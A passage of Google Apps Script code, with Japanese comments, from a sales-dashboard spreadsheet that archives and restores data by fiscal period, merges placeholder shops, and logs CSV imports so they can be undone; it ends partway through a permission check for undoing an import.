/** 期番号から「46期（2025年11月～2026年10月）」のような表示用ラベルを作る */
function fiscalYearLabel_(periodNumber) {
  const fiscalStartCalYear = FISCAL_BASE_START_CAL_YEAR + (periodNumber - FISCAL_BASE_PERIOD);
  return periodNumber + '期（' + fiscalStartCalYear + '年11月～' + (fiscalStartCalYear + 1) + '年10月）';
}

/** 期ごとのアーカイブ用スプレッドシートID一覧を読み込む（{"46":{"id","url"}, ...}） */
function getArchiveSpreadsheetMap_() {
  const raw = PropertiesService.getScriptProperties().getProperty(ARCHIVE_SPREADSHEET_MAP_PROPERTY_KEY);
  if (!raw) return {};
  try {
    return JSON.parse(raw) || {};
  } catch (e) {
    return {};
  }
}

function saveArchiveSpreadsheetMap_(map) {
  PropertiesService.getScriptProperties().setProperty(ARCHIVE_SPREADSHEET_MAP_PROPERTY_KEY, JSON.stringify(map));
}

/**
 * 指定した期（または期不明バケット）のアーカイブ用スプレッドシートを取得する。
 * 無ければ新規作成してIDを記憶する。
 * @param {string} periodKey 期番号を文字列化したもの、または ARCHIVE_UNKNOWN_PERIOD_KEY
 * @param {{map: (Object|null), spreadsheets: Object}=} runCache 1回のarchiveOldData_実行内で
 *   プロパティの再読込・スプレッドシートの再オープンを避けるための使い回しキャッシュ（省略可）
 */
function getOrCreateArchiveSpreadsheetForPeriod_(periodKey, runCache) {
  const key = String(periodKey);
  if (runCache && runCache.spreadsheets[key]) return runCache.spreadsheets[key];

  const map = (runCache && runCache.map) ? runCache.map : getArchiveSpreadsheetMap_();
  if (runCache) runCache.map = map;

  let archiveSs = null;
  if (map[key]) {
    try {
      archiveSs = SpreadsheetApp.openById(map[key].id);
    } catch (e) {
      // 保存されていたIDのファイルが開けない（削除された等）場合は作り直す
    }
  }
  if (!archiveSs) {
    const fileName = key === ARCHIVE_UNKNOWN_PERIOD_KEY
      ? '未成約リスト履歴アーカイブ_期不明'
      : '未成約リスト履歴アーカイブ_' + fiscalYearLabel_(Number(key));
    archiveSs = SpreadsheetApp.create(fileName);
    map[key] = { id: archiveSs.getId(), url: archiveSs.getUrl() };
    saveArchiveSpreadsheetMap_(map); // 作成の都度保存する（実行が途中で打ち切られても作成済み分を見失わないように）
  }
  if (runCache) runCache.spreadsheets[key] = archiveSs;
  return archiveSs;
}

/** 行全体を比べるための文字列。数値化・桁落ち（046と46）・前後の空白の違いは同じものとして扱う */
function rowSignature_(row) {
  return row.map(function (v) {
    if (Object.prototype.toString.call(v) === '[object Date]') return normalizeTargetDate_(v);
    return canonicalKeyPart_(v);
  }).join('\u0001');
}

/**
 * 退避先のシートに既にある行（全列が同一）を、これから書く行の中から取り除いて返す。
 * 同じ内容の行が複数あっても、退避先にある件数ぶんだけを取り除く（件数は保たれる）。
 */
function excludeAlreadyArchivedRows_(archiveSheet, rows) {
  const lastRow = archiveSheet.getLastRow();
  if (lastRow < 2 || rows.length === 0) return rows;
  const existing = archiveSheet.getRange(2, 1, lastRow - 1, HEADERS_MAIN.length).getValues();
  const remaining = {};
  existing.forEach(function (r) {
    const sig = rowSignature_(r);
    remaining[sig] = (remaining[sig] || 0) + 1;
  });
  return rows.filter(function (r) {
    const sig = rowSignature_(r);
    if (remaining[sig] > 0) { remaining[sig]--; return false; }
    return true;
  });
}

// ---- 履歴アーカイブから画面へ戻す ----------------------------------------------------
// 保存期間を「当期のみ」から「当期＋前期」へ広げたとき、すでに前期がアーカイブへ退避されていた場合に、
// 退避済みの行を店舗のシートへ戻す。表示範囲の外の期は、戻しても次回のアーカイブで再び退避されるため戻せない。

/** 取り込みの重複判定と同じキー（対象年月日＋営業所コード＋社員番号＋都市コード＋出発年月） */
function rowDedupKey_(row) {
  return [normalizeTargetDate_(row[4]), row[5], row[6], row[9], row[11]].map(canonicalKeyPart_).join('｜');
}

/** 履歴アーカイブにある期の一覧。画面に戻せる（表示範囲に含まれる）期かどうかつき（マスタ管理者のみ） */
function getRestorableArchives() {
  try {
    assertCanManageMaster_();
    const cutoff = getRetentionCutoffDate_();
    const map = getArchiveSpreadsheetMap_();
    const list = Object.keys(map).filter(function (k) { return /^\d+$/.test(k); }).map(function (k) {
      const no = Number(k);
      return { periodNumber: no, label: fiscalYearLabel_(no), url: map[k].url, restorable: periodStartDate_(no, 'first_half') >= cutoff };
    }).sort(function (a, b) { return b.periodNumber - a.periodNumber; });
    return { success: true, archives: list };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * 指定した期のアーカイブを、店舗のシートへ戻す（マスタ管理者のみ）。apply が false のときは件数の確認だけ。
 * 戻した行は、アーカイブ側から取り除く（二重に残さない）。すでに同じ相談の行が店舗のシートにある場合は戻さない。
 */
function restoreArchivedPeriod(periodNumber, apply) {
  if (!apply) return restoreArchivedPeriodImpl_(periodNumber, false);
  return lockedEndpoint_(function () { return restoreArchivedPeriodImpl_(periodNumber, true); });
}

/** restoreArchivedPeriod の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function restoreArchivedPeriodImpl_(periodNumber, apply) {
  try {
    assertCanManageMaster_();
    const no = Number(periodNumber);
    if (!isFinite(no) || no < 1) throw new Error('期の指定が正しくありません。');
    const terms = getFiscalTerms_();
    if (periodStartDate_(no, 'first_half') < getRetentionCutoffDate_()) {
      throw new Error(fiscalYearLabel_(no) + ' は現在の表示範囲（' + terms.map(function (t) { return t.label; }).join('、') + '）の外のため、' +
        '画面に戻しても次回のアーカイブで再び退避されます。戻せるのは表示範囲に含まれる期だけです。');
    }
    const map = getArchiveSpreadsheetMap_();
    if (!map[String(no)]) {
      return { success: true, applied: !!apply, label: fiscalYearLabel_(no), found: false, restoredCount: 0, perShop: {}, skipped: [], keptDifferent: 0, remainingSheets: [] };
    }
    const archiveSs = SpreadsheetApp.openById(map[String(no)].id);
    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const perShop = {};
    const skipped = [];
    const remainingSheets = [];
    let restoredCount = 0;
    let keptDifferent = 0;

    archiveSs.getSheets().forEach(function (archSheet) {
      const name = archSheet.getName();
      const lastRow = archSheet.getLastRow();
      if (lastRow < 2) return;
      if (apply && executionElapsedMs_() > ARCHIVE_TIME_BUDGET_MS) { remainingSheets.push(name); return; }
      const live = ss.getSheetByName(name);
      if (!live || !isShopDataSheet_(live)) {
        skipped.push({ name: name, rows: lastRow - 1 });
        return;
      }
      const archRows = archSheet.getRange(2, 1, lastRow - 1, HEADERS_MAIN.length).getValues();
      const liveLast = live.getLastRow();
      const liveByKey = {}; // キー → まだ対応していない店舗側の行（内容の照合値）
      if (liveLast >= 2) {
        live.getRange(2, 1, liveLast - 1, HEADERS_MAIN.length).getValues().forEach(function (r) { const k = rowDedupKey_(r); (liveByKey[k] = liveByKey[k] || []).push(rowSignature_(r)); });
      }
      const toRestore = [];
      const toRestoreIdx = [];
      const dropIdx = []; // 戻す行＋店舗のシートに同じ内容で既にある行（アーカイブから取り除いてよい行）
      const rest = []; // 店舗側に同じ内容の行が無かったもの
      archRows.forEach(function (r, i) {
        if (r.every(function (v) { return v === '' || v === null; })) return;
        const pool = liveByKey[rowDedupKey_(r)] || [];
        const at = pool.indexOf(rowSignature_(r));
        if (at !== -1) { pool.splice(at, 1); dropIdx.push(i); } else rest.push(i);
      });
      rest.forEach(function (i) {
        const pool = liveByKey[rowDedupKey_(archRows[i])] || [];
        if (pool.length > 0) { pool.shift(); keptDifferent++; return; } // 同じ相談が別の内容で既にある
        toRestore.push(archRows[i]);
        toRestoreIdx.push(i);
        dropIdx.push(i);
      });
      dropIdx.sort(function (a, b) { return a - b; });
      if (toRestore.length === 0 && dropIdx.length === 0) return;
      perShop[name] = toRestore.length;
      restoredCount += toRestore.length;
      if (!apply) return;

      if (toRestore.length > 0) {
        const startRow = live.getLastRow() + 1;
        ensureRowCapacity_(live, startRow + toRestore.length - 1);
        setValuesSafe_(live.getRange(startRow, 1, toRestore.length, HEADERS_MAIN.length), toRestore);
      }
      // 店舗のシートへ書き終えてから、アーカイブ側の行を取り除く（途中で止まっても、データは失われず重複するだけ）
      if (archSheet.getMaxRows() < lastRow + 2) archSheet.insertRowsAfter(archSheet.getMaxRows(), lastRow + 2 - archSheet.getMaxRows());
      const runs = [];
      dropIdx.forEach(function (idx) {
        const last = runs[runs.length - 1];
        if (last && last.start + last.count === idx) last.count++; else runs.push({ start: idx, count: 1 });
      });
      for (let k = runs.length - 1; k >= 0; k--) archSheet.deleteRows(runs[k].start + 2, runs[k].count);
    });

    return { success: true, applied: !!apply, label: fiscalYearLabel_(no), found: true, url: map[String(no)].url,
      restoredCount: restoredCount, perShop: perShop, skipped: skipped, keptDifferent: keptDifferent, remainingSheets: remainingSheets };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/** アーカイブ側に、店舗ごとの27列ヘッダー付きシートを用意する（無ければ作る） */
function ensureArchiveShopSheet_(archiveSs, shopName) {
  let sheet = archiveSs.getSheetByName(shopName);
  if (!sheet) {
    sheet = archiveSs.insertSheet(shopName);
  }
  // 見出し（1行目）が書き込み済みなら、シートの準備は完了している。
  // 準備の途中で処理が止まった場合（時間切れ・一時エラー）は、見出しが無いまま
  // シートだけが残るため、次回の実行でここからやり直せるよう「見出しを最後に書く」順にしている。
  if (String(sheet.getRange(1, 1).getValue() || '').trim() === '') {
    // 新規シートの既定列数（26列）はHEADERS_MAIN（27列）に満たないため、書き込み前に必ず広げる
    // （InitSheet.gsのcreateShopSheets_と同じ理由・同じ対処）
    ensureColumnCount_(sheet, HEADERS_MAIN.length);

    // 営業所コード・社員番号・対象年月日などは、既定の書式のままだと「046」→46、「01234」→1234、
    // 月「03」→3 のように先頭の0が消える。元の店舗シートと同じ列を「書式なしテキスト」にして
    // 退避した行が1文字も変わらないようにする（InitSheet.gs の repairOfficeCodeFormatting_ と同じ列）
    [4, 5, 6, 7, 12, 17, 18, 21, 24].forEach(function (c) {
      sheet.getRange(1, c, sheet.getMaxRows(), 1).setNumberFormat('@');
    });

    sheet.getRange(1, 1, 1, HEADERS_MAIN.length).setValues([HEADERS_MAIN]);
    sheet.getRange(1, 1, 1, HEADERS_MAIN.length)
      .setFontWeight('bold').setBackground('#1c4587').setFontColor('#ffffff').setHorizontalAlignment('center');
    sheet.setFrozenRows(1);

    // 新規作成直後だけ存在する既定シート（「シート1」「Sheet1」）が空のまま残らないよう削除する
    const defaultSheet = archiveSs.getSheetByName('シート1') || archiveSs.getSheetByName('Sheet1');
    if (defaultSheet && archiveSs.getSheets().length > 1) {
      archiveSs.deleteSheet(defaultSheet);
    }
  }
  return sheet;
}

/**
 * 「未設定(店番)」として仮登録された店舗を、同じ店番の正式な店舗へ統合する（マスタ管理者のみ）。
 * 店番の桁落ち不具合により、正式な店舗があるのに仮登録が重複して作られてしまった
 * 環境を元に戻すための処理。
 * ・仮登録シートのデータを正式な店舗シートへ移す（重複する行は移さない）
 * ・スタッフが入力した内容はそのまま保持する
 * ・移し終えた仮登録シートは削除し、店舗マスタからも行を取り除く
 * ・同じ店番に正式な店舗が無い仮登録は、そのまま残す（消すと実績が失われるため）
 */
function mergePlaceholderShops() {
  return lockedEndpoint_(function () { return mergePlaceholderShopsImpl_(); });
}

/** mergePlaceholderShops の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function mergePlaceholderShopsImpl_() {
  try {
    assertCanManageMaster_();
    const ss = SpreadsheetApp.getActiveSpreadsheet();

    // まず、店番から正式名称が分かる仮登録は名前を戻す。
    // （初期の10店舗が登録される前にCSVを取り込むと、全店が「未設定(店番)」として
    //   仮登録されてしまい、統合先の正式な店舗が存在しない状態になる）
    const restored = restoreKnownShopNames_(ss);

    const rows = getAllShopMasterRows_();
    if (rows === null) throw new Error(setupRequiredMessage_('店舗マスタ'));

    // 店番ごとに「正式な店舗」と「仮登録」を仕分ける
    const realByCode = {};
    rows.forEach(function (s) {
      if (!isPlaceholderShopName_(s.name)) realByCode[s.code] = s;
    });
    const placeholders = rows.filter(function (s) {
      return isPlaceholderShopName_(s.name) && realByCode[s.code];
    });

    let mergedCount = 0;
    let movedRowCount = 0;
    const details = [];
    const removeRowIndexes = [];

    placeholders.forEach(function (ph) {
      const target = realByCode[ph.code];
      const fromSheet = ss.getSheetByName(ph.name);
      const toSheet = ss.getSheetByName(target.name);
      if (!toSheet) return; // 移動先が無ければ触らない

      let moved = 0;
      if (fromSheet) {
        const lastRow = fromSheet.getLastRow();
        if (lastRow >= 2) {
          const values = fromSheet.getRange(2, 1, lastRow - 1, HEADERS_MAIN.length).getValues();

          // 移動先に既にある行は移さない（重複を増やさないため）。条件が同じ別のお客様の行は、件数で比べて残す
          const toLastRow = toSheet.getLastRow();
          const toMove = pickNewRows_(values.filter(function (r) {
            return r.some(function (c) { return String(c === null || c === undefined ? '' : c).trim() !== ''; });
          }), toLastRow >= 2 ? toSheet.getRange(2, 1, toLastRow - 1, HEADERS_MAIN.length).getValues() : []).fresh;

          if (toMove.length > 0) {
            const startRow = toSheet.getLastRow() + 1;
            ensureRowCapacity_(toSheet, startRow + toMove.length - 1);
            setValuesSafe_(toSheet.getRange(startRow, 1, toMove.length, HEADERS_MAIN.length), toMove);
            moved = toMove.length;
          }
        }
        ss.deleteSheet(fromSheet);
      }

      removeRowIndexes.push(ph.rowIndex);
      mergedCount++;
      movedRowCount += moved;
      details.push(ph.name + ' → ' + target.name + '（' + moved + '件）');
    });

    // 店舗マスタから仮登録の行を取り除く（行番号のずれを避けるため後ろから消す）
    if (removeRowIndexes.length > 0) {
      const masterSheet = ss.getSheetByName(SHOP_MASTER_SHEET_NAME);
      removeRowIndexes.sort(function (a, b) { return b - a; }).forEach(function (rowIndex) {
        masterSheet.deleteRow(rowIndex);
      });
    }

    return {
      success: true,
      mergedCount: mergedCount,
      movedRowCount: movedRowCount,
      details: details,
      renamedCount: restored.renamedCount,
      renamedDetails: restored.details
    };
  } catch (err) {
    return { success: false, error: err.message, detail: err.stack };
  }
}

/**
 * 店舗名が「未設定(店番)」のままなら、CSVの営業所名で正しい名前に直す。
 * 店舗マスタの行・データシート名・店舗別サマリの表記をまとめて更新する。
 * @return {string} 直した後の店舗名（直さなかった場合は空文字）
 */
function renameShopIfPlaceholder_(ss, officeCode, currentName, newName) {
  if (!newName || !isPlaceholderShopName_(currentName)) return '';

  const rows = getAllShopMasterRows_() || [];
  // 同じ名前が他の店舗で使われている場合は変えない（名前の重複を作らない）
  if (rows.some(function (s) { return s.code !== officeCode && s.name === newName; })) return '';
  if (ss.getSheetByName(newName) || String(newName).length > 100) return ''; // 同名シートがある場合・長すぎる名前も触らない

  const target = rows.filter(function (s) { return s.code === officeCode; })[0];
  if (!target) return '';

  const dataSheet = ss.getSheetByName(currentName);
  if (dataSheet) dataSheet.setName(newName); // 集計式の参照はGoogleシートが自動で追従する

  const masterSheet = ss.getSheetByName(SHOP_MASTER_SHEET_NAME);
  if (masterSheet) masterSheet.getRange(target.rowIndex, 2).setValue(safeCell_(newName));
  updateShopNameInSummary_(ss, officeCode, newName);

  return newName;
}

/**
 * 「未設定(店番)」のうち、店番から正式名称が分かるものを正しい店舗名へ戻す。
 * 初期10店舗が登録される前にCSVを取り込むと、全店舗が仮登録になってしまうため、
 * 既知の店番については名前を復元する。
 * ・同じ名前の店舗が既にある場合は触らない（統合の対象として扱う）
 * ・店番が既知の一覧に無い場合はそのまま（本当に新しい店舗の可能性があるため）
 * @return {{renamedCount:number, details:string[]}}
 */
function restoreKnownShopNames_(ss) {
  const masterSheet = ss.getSheetByName(SHOP_MASTER_SHEET_NAME);
  const rows = getAllShopMasterRows_();
  if (!masterSheet || rows === null) return { renamedCount: 0, details: [] };

  const knownNameByCode = {};
  DEFAULT_SHOP_LIST.forEach(function (s) { knownNameByCode[s.code] = s.name; });

  const usedNames = {};
  rows.forEach(function (r) { usedNames[r.name] = true; });

  let renamedCount = 0;
  const details = [];

  rows.forEach(function (r) {
    if (!isPlaceholderShopName_(r.name)) return;
    const properName = knownNameByCode[r.code];
    if (!properName || usedNames[properName]) return;

    const dataSheet = ss.getSheetByName(r.name);
    if (dataSheet) {
      dataSheet.setName(properName); // 集計式の参照はGoogleシートが自動で追従する
    }
    masterSheet.getRange(r.rowIndex, 2).setValue(safeCell_(properName));
    updateShopNameInSummary_(ss, r.code, properName);

    delete usedNames[r.name];
    usedNames[properName] = true;
    renamedCount++;
    details.push(r.name + ' → ' + properName);
  });

  return { renamedCount: renamedCount, details: details };
}

/**
 * 取り込み済みのデータ行をすべて削除する（マスタ管理者のみ／取り消せない）。
 * 見出し行と、店舗マスタ・スタッフマスタは残す。
 * 誤操作を防ぐため、確認文字列の一致を必須にしている。
 * @param {string} confirmText 利用者が入力した確認文字列
 */
function clearAllImportedData(confirmText) {
  return lockedEndpoint_(function () { return clearAllImportedDataImpl_(confirmText); });
}

/** clearAllImportedData の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function clearAllImportedDataImpl_(confirmText) {
  try {
    assertCanManageMaster_();
    if (String(confirmText || '').trim() !== '削除') {
      throw new Error('確認のため「削除」と入力してください。データは削除していません。');
    }
    const ss = SpreadsheetApp.getActiveSpreadsheet();
    // 「無効」にした店舗のシートにもデータが残るため、有効な店舗だけを見る
    // getShopList_() ではなく店舗マスタの全行を対象にする。
    const rows = getAllShopMasterRows_();
    const shops = (rows === null) ? DEFAULT_SHOP_LIST.slice() : rows;
    let cleared = 0;
    const clearedSheets = {};
    shops.forEach(function (shop) {
      if (!shop.name || clearedSheets[shop.name]) return;
      const sheet = ss.getSheetByName(shop.name);
      if (!sheet) return;
      clearedSheets[shop.name] = true;
      const lastRow = sheet.getLastRow();
      if (lastRow < 2) return;
      sheet.getRange(2, 1, lastRow - 1, HEADERS_MAIN.length).clearContent();
      cleared += lastRow - 1;
    });
    return { success: true, clearedCount: cleared };
  } catch (err) {
    return { success: false, error: err.message, detail: err.stack };
  }
}

/**
 * 初期セットアップがまだ済んでいないときの案内文。
 * 「setupAllSheets() を実行」では何をすればよいか伝わらないため、
 * 画面上のボタンとスプレッドシート側のメニュー、両方の手順を示す。
 */
function setupRequiredMessage_(sheetName) {
  return '「' + sheetName + '」シートがまだ作られていません（初期セットアップが未実行です）。\n' +
    'この画面の上部に出ている「初期セットアップを実行する」ボタンを押してください。\n' +
    'ボタンが出ていない場合は、元のスプレッドシートを開き、メニューバーの\n' +
    '「未成約ダッシュボード」→「① 全シートを初期化（InitSheet）」を実行してください。';
}

/**
 * 初期セットアップが済んでいるか（店舗マスタ・スタッフマスタが存在するか）を返す。
 * 画面側は、未完了ならセットアップ用のボタンを出す。
 */
function getSetupStatus() {
  try {
    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const missing = [SHOP_MASTER_SHEET_NAME, STAFF_MASTER_SHEET_NAME].filter(function (name) {
      return !ss.getSheetByName(name);
    });
    const ctx = getCurrentUserContext_();
    let unlinkedShops = [];
    if (missing.length === 0) {
      try { unlinkedShops = findUnlinkedShops_(ss); } catch (e) { unlinkedShops = []; }
    }
    return {
      success: true,
      ready: missing.length === 0,
      missingSheets: missing,
      canRunSetup: ctx.canManageMaster,
      // 店舗マスタに載っているのに、同じ名前のデータシートが無い店舗（＝画面にデータが出ない店舗）の数。
      // 名前は管理権限のある人にだけ返す。
      unlinkedShopCount: unlinkedShops.length,
      unlinkedShopNames: ctx.canManageMaster ? unlinkedShops.map(function (s) { return s.name; }) : []
    };
  } catch (err) {
    return { success: false, error: err.message, detail: err.stack };
  }
}

/**
 * ウェブアプリ側から初期セットアップ（全シート構築）を実行する。
 * スプレッドシートのメニューを開かなくても導入を完了できるようにするためのもの。
 * 何度実行しても安全で、既存シートのデータは失われない。
 */
function runInitialSetup() {
  return lockedEndpoint_(function () { return runInitialSetupImpl_(); });
}

/** runInitialSetup の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function runInitialSetupImpl_() {
  try {
    assertCanManageMaster_();
    buildAllSheets_();
    const status = getSetupStatus();
    if (!status.ready) {
      throw new Error('セットアップを実行しましたが、次のシートが作成されていません: ' +
        status.missingSheets.join('、'));
    }
    return { success: true, shopCount: getShopList_().length };
  } catch (err) {
    return { success: false, error: err.message, detail: err.stack };
  }
}

// ---- 取込履歴と、1回ぶんの取込の取り消し --------------------------------------------
// 「取込履歴」…いつ・誰が・どのファイルを取り込み、何件入ったか（1取込＝1行）
// 「取込明細」…取り消すときに「どの行がその取込で入ったか」を見つけるための控え。
//              店舗のシートに列を足すと既存の環境で列がずれるため、別のシートに持つ。保管は取り消せる期間だけ。
const IMPORT_LOG_SHEET_NAME = '取込履歴';
const IMPORT_DETAIL_SHEET_NAME = '取込明細';
const IMPORT_LOG_HEADERS = ['取込ID', '取込日時', '取り込んだ人', 'メール', 'ファイル名', '取込件数', '重複スキップ', '範囲外スキップ',
  '未登録店舗スキップ', '日付不正スキップ', '新規スタッフ', '状態', '取消日時', '取消した人', '取消件数', '残した件数', '同じ内容の別件'];
const IMPORT_UNDO_DAYS = 30;               // 取り消せる日数
const IMPORT_HISTORY_LIMIT = 50;           // 画面に出す件数
const IMPORT_DETAIL_CELL_CHARS = 40000;    // 1セルに入れる明細の長さ（スプレッドシートの上限は5万文字）
// スタッフが入力する列（1つでも入っていれば「入力済み」とみなし、取り消しても消さない）
const STAFF_INPUT_COLUMN_INDEXES = [0, 1, 2, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26];

/** CSV由来の項目（相談の内容）を1つの文字列にする */
function csvAttributeText_(row, withDetail) {
  return [8, 10, 12, 13, 14].concat(withDetail ? [15] : []).map(function (i) {
    return normalizeForMatch_(serializeCellValue_(row[i]));
  }).join('｜');
}

/**
 * 「対象年月日・店舗・担当者・都市・出発年月」が同じ相談は、別のお客様でもCSVからは見分けられない。
 * そこで有無ではなく件数で比べる：すでにある件数ぶんだけを重複とし、それを超える行は別のお客様として新しい行にする。
 * （同じCSVを取り込み直しても、件数が同じなので増えない）
 * どの行が既にあるものかは、内容がより近いものから順に対応させる。
 * @param {Array[]} rows これから入れる行
 * @param {Array[]} existingRows すでにある行
 * @return {{fresh:Array[], skipped:number}}
 */
function pickNewRows_(rows, existingRows) {
  const existing = {}; // キー → まだ対応していない既存の行
  existingRows.forEach(function (r) {
    const k = rowDedupKey_(r);
    (existing[k] = existing[k] || []).push({ full: csvAttributeText_(r, true), base: csvAttributeText_(r, false) });
  });
  const matched = rows.map(function () { return false; });
  const keys = rows.map(rowDedupKey_);
  [function (e, r) { return e.full === csvAttributeText_(r, true); },
    function (e, r) { return e.base === csvAttributeText_(r, false); },
    function () { return true; }].forEach(function (isSame) {
    rows.forEach(function (r, i) {
      const pool = existing[keys[i]];
      if (matched[i] || !pool) return;
      for (let p = 0; p < pool.length; p++) {
        if (!isSame(pool[p], r)) continue;
        pool.splice(p, 1);
        matched[i] = true;
        return;
      }
    });
  });
  const fresh = rows.filter(function (r, i) { return !matched[i]; });
  return { fresh: fresh, skipped: rows.length - fresh.length };
}

/** 異動で店舗（営業所コード）が変わっても、同じ相談だと分かるキー */
function movedRowKey_(row) {
  return [normalizeTargetDate_(row[4]), row[6], row[9], row[11]].map(canonicalKeyPart_).join('｜') + '｜' + csvAttributeText_(row, false);
}

/** 文字列の短い照合値（FNV-1a 32ビット） */
function shortHash_(text) {
  let h = 0x811c9dc5;
  for (let i = 0; i < text.length; i++) {
    h ^= text.charCodeAt(i);
    h = Math.imul(h, 0x01000193) >>> 0;
  }
  return h.toString(36);
}

/** 取込明細に控える1行ぶん：[対象年月日, 社員番号, 都市コード, 出発年月, 内容の照合値] */
function importDetailEntry_(row) {
  return [normalizeTargetDate_(row[4]), row[6], row[9], row[11]].map(canonicalKeyPart_).concat([shortHash_(csvAttributeText_(row, true))]);
}

/** 内容まで完全に同じ相談を表す短いキー（店舗が変わっても同じ） */
function twinKey_(row) {
  return shortHash_(importDetailEntry_(row).join('｜'));
}

/**
 * 内容まで完全に同じ相談が、CSVに2件以上あったときの件数（twinKey_ → 件数）。
 * 「重複した行を削除する」で、別のお客様の行まで消さないために使う。
 */
function readTwinCounts_(ss) {
  const result = {};
  const col = IMPORT_LOG_HEADERS.indexOf('同じ内容の別件') + 1;
  const sheet = ss.getSheetByName(IMPORT_LOG_SHEET_NAME);
  if (!sheet || sheet.getLastRow() < 2 || sheet.getMaxColumns() < col) return result;
  sheet.getRange(2, col, sheet.getLastRow() - 1, 1).getValues().forEach(function (r) {
    String(r[0] || '').split(' ').forEach(function (part) {
      const m = /^([0-9a-z]+)\*(\d+)$/.exec(part);
      if (m) result[m[1]] = Math.max(result[m[1]] || 0, Number(m[2]));
    });
  });
  return result;
}

/** 見出し付きのシートを用意する（無ければ作る）。値が数値や日付に化けないよう全列を文字列にする */
function ensureTextSheet_(ss, name, headers) {
  let sheet = ss.getSheetByName(name);
  if (!sheet) sheet = ss.insertSheet(name);
  if (String(sheet.getRange(1, headers.length).getValue()) !== headers[headers.length - 1]) { // 無い、または前の版で項目が少ない
    sheet.getRange(1, 1, sheet.getMaxRows(), headers.length).setNumberFormat('@');
    sheet.getRange(1, 1, 1, headers.length).setValues([headers]).setFontWeight('bold').setBackground('#1c4587').setFontColor('#ffffff');
    sheet.setFrozenRows(1);
  }
  return sheet;
}

function nowText_() {
  return Utilities.formatDate(new Date(), Session.getScriptTimeZone(), 'yyyy-MM-dd HH:mm');
}

/** 取り消せる期間内の取込か（取込IDに入っている日付で判定） */
function isWithinUndoPeriod_(importId) {
  const m = /^IMP(\d{8})/.exec(String(importId || ''));
  if (!m) return false;
  const limit = new Date(Date.now() - IMPORT_UNDO_DAYS * 24 * 60 * 60 * 1000);
  return m[1] >= Utilities.formatDate(limit, Session.getScriptTimeZone(), 'yyyyMMdd');
}

/** 取り消せる期間を過ぎた明細を消す（古い順に並んでいるので、先頭のかたまりだけを見ればよい） */
function pruneImportDetails_(sheet) {
  const lastRow = sheet.getLastRow();
  if (lastRow < 2) return;
  const ids = sheet.getRange(2, 1, lastRow - 1, 1).getValues();
  let n = 0;
  while (n < ids.length && !isWithinUndoPeriod_(ids[n][0])) n++;
  if (n === 0) return;
  if (sheet.getMaxRows() < lastRow + 2) sheet.insertRowsAfter(sheet.getMaxRows(), lastRow + 2 - sheet.getMaxRows());
  sheet.deleteRows(2, n);
}

/** 取込の開始を記録する。明細 → 履歴（処理中）の順に書き、データはこのあとに書き込まれる */
function startImportLog_(ss, ctx, fileName, rowsBySheet, counts, twinCounts) {
  const id = 'IMP' + Utilities.formatDate(new Date(), Session.getScriptTimeZone(), 'yyyyMMddHHmmss') + '-' +
    ('000' + Math.floor(Math.random() * 46656).toString(36)).slice(-3);
  const detailRows = [];
  let total = 0;
  Object.keys(rowsBySheet).forEach(function (sheetName) {
    const byOffice = {};
    rowsBySheet[sheetName].forEach(function (row) {
      total++;
      if (!byOffice[row[5]]) byOffice[row[5]] = [];
      byOffice[row[5]].push(JSON.stringify(importDetailEntry_(row)));
    });
    Object.keys(byOffice).forEach(function (office) {
      let chunk = [];
      let len = 0;
      const push = function () { if (chunk.length) detailRows.push([id, office, '[' + chunk.join(',') + ']']); chunk = []; len = 0; };
      byOffice[office].forEach(function (text) {
        if (len + text.length + 1 > IMPORT_DETAIL_CELL_CHARS) push();
        chunk.push(text);
        len += text.length + 1;
      });
      push();
    });
  });

  if (detailRows.length > 0) {
    const detail = ensureTextSheet_(ss, IMPORT_DETAIL_SHEET_NAME, ['取込ID', '営業所コード', '明細（取り消し用。編集しないでください）']);
    pruneImportDetails_(detail);
    const start = detail.getLastRow() + 1;
    ensureRowCapacity_(detail, start + detailRows.length - 1);
    setValuesSafe_(detail.getRange(start, 1, detailRows.length, 3), detailRows);
  }

  const log = ensureTextSheet_(ss, IMPORT_LOG_SHEET_NAME, IMPORT_LOG_HEADERS);
  const rowIndex = log.getLastRow() + 1;
  ensureRowCapacity_(log, rowIndex);
  setValuesSafe_(log.getRange(rowIndex, 1, 1, IMPORT_LOG_HEADERS.length), [[
    id, nowText_(), ctx.employeeName || ctx.email || '（不明）', ctx.email || '', String(fileName || '').substring(0, 200), total,
    counts.duplicate, counts.outOfScope, counts.unregisteredShop, counts.invalidDate, counts.newStaff,
    total > 0 ? '処理中' : '取込なし', '', '', '', '',
    Object.keys(twinCounts).filter(function (k) { return twinCounts[k] > 1; })
      .map(function (k) { return k + '*' + twinCounts[k]; }).join(' ').substring(0, 49000)
  ]]);
  return { id: id, sheet: log, rowIndex: rowIndex, total: total };
}

/** 取込の完了を記録する。ここで失敗しても取込自体は済んでいるので、エラーにはしない（「処理中」のままでも取り消せる） */
function finishImportLog_(log) {
  if (log.total === 0) return;
  try {
    log.sheet.getRange(log.rowIndex, IMPORT_LOG_HEADERS.indexOf('状態') + 1).setValue('有効');
  } catch (e) {
    errorForClient_(e);
  }
}

/** 取込履歴の行を読む（新しい順）。シートが無ければ空 */
function readImportLogs_(ss, limit) {
  const sheet = ss.getSheetByName(IMPORT_LOG_SHEET_NAME);
  if (!sheet || sheet.getLastRow() < 2) return [];
  const lastRow = sheet.getLastRow();
  const first = limit ? Math.max(2, lastRow - limit + 1) : 2;
  return sheet.getRange(first, 1, lastRow - first + 1, IMPORT_LOG_HEADERS.length).getValues().map(function (r, i) {
    const o = { rowIndex: first + i };
    IMPORT_LOG_HEADERS.forEach(function (h, c) { o[h] = String(serializeCellValue_(r[c])); });
    return o;
  }).filter(function (o) { return o['取込ID'] !== ''; }).reverse();
}

/** この取込を、この人が取り消せない理由（取り消せるときは空文字）。マスタ管理は全員分、AL・管理者は自分の取込だけ */
function importUndoDenialReason_(ctx, log) {
  const own = !!ctx.email && log['メール'].toLowerCase() === String(ctx.email).toLowerCase();
  if (!ctx.canManageMaster && !own) return '他の方の取込は取り消せません（マスタ管理者は取り消せます）。';
